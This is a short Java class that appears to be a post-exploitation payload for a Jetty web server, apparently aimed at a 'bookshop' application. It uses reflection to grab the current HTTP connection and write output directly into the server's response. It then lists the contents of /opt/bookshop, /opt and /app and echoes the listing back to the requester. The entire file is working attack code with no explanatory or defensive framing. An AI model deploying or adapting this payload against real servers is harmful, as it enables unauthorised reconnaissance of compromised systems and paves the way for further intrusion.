import java.nio.file.*;

public class ListDir {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    String[] dirs = {"/opt/bookshop", "/opt", "/app"};
    for (String d : dirs) {
      sb.append("== ").append(d).append(" ==\n");
      try (java.util.stream.Stream<Path> st = Files.list(Paths.get(d))) {
        st.forEach(p -> sb.append(p.getFileName()).append("\n"));
      } catch (Exception e) {
        sb.append("ERR:").append(e.getClass().getSimpleName()).append("\n");
      }
    }
    echo(sb.toString());
  }
}
